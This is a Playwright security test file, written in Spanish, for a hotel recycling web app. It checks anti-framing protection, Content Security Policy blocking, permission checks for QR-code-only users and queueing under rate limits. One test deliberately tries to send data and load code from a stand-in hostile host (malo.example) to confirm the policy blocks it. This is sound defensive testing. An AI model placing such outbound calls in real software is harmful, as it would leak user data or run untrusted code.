// v54.2: lo que no debe poder hacer quien solo ha visto el cartel del QR, ni otra página.
const { test, expect } = require("@playwright/test");
const { nubeFalsa } = require("./nube"), { abrirEmpresa, vigilar, sinErrores } = require("./ayuda");
const HOTEL = { code: "HOTEL234", admin_code: "RESP1", name: "Hotel Prueba", admins: ["marta@hotel.es"] };
const entra = async page => { await page.goto("/index.html?entrar=1"); await page.fill("#cuc", "HOTEL234"); await page.press("#cuc", "Enter"); await page.waitForFunction(() => typeof ORG !== "undefined" && ORG && ORG.code); };

test("la app no se abre dentro de otra página", async ({ page }) => {
  await page.goto("http://otra.localhost:8123/icons/icon-192.png");
  await page.evaluate(() => { const i = document.createElement("iframe"); i.src = "http://localhost:8123/index.html"; document.body.append(i); }); const f = page.frameLocator("iframe");
  await expect(f.locator("body > a")).toBeVisible(); await expect(f.locator("#app")).toHaveCount(0); await expect(f.locator("button")).toHaveCount(0);
  await page.evaluate(() => { document.querySelector("iframe").src = "http://localhost:8123/admin.html"; }); await expect(f.locator("html")).toBeHidden();
});

test("la app no puede mandar datos a otro servidor", async ({ page }) => {
  const errores = vigilar(page); await abrirEmpresa(page, { demo: true }); await sinErrores(errores.filter(e => !/Content Security/.test(e)));
  const r = await page.evaluate(async () => { const v = []; document.addEventListener("securitypolicyviolation", e => v.push(e.effectiveDirective)); await fetch("https://malo.example/?d=1").catch(() => {}); const i = new Image(); i.src = "https://malo.example/x.png"; await import("https://cdn.jsdelivr.net/npm/malo@1").catch(() => {}); await new Promise(r => setTimeout(r, 300)); return v; });
  expect(r).toEqual(expect.arrayContaining(["connect-src", "img-src", "script-src-elem"]));
});

test("solo con el código no se cambia el mapa", async ({ page, context }) => {
  await nubeFalsa(context, { orgs: [HOTEL] }); await entra(page);
  expect(await page.evaluate(() => { ORG.acc = { account: false }; ORG.is_admin = false; const a = mpCan(); ORG.acc = { account: true }; return [a, mpCan()]; })).toEqual([false, true]);
});

test("si hay demasiadas recogidas en una hora, esperan y no se pierden", async ({ page, context }) => {
  await nubeFalsa(context, { orgs: [HOTEL] }); await entra(page);
  await page.route("**/rpc/ep_add", r => r.fulfill({ status: 500, contentType: "application/json", body: JSON.stringify({ code: "54000", message: "Demasiados registros en la última hora" }) }));
  const n = await page.evaluate(async () => { setQ([]); await cloudAdd({ ts: Date.now(), clase: CLASES[0], zona: ZONAS[0], tipo: "papel", kg: 2 }); return Q().length; });
  expect(n).toBe(1);
});
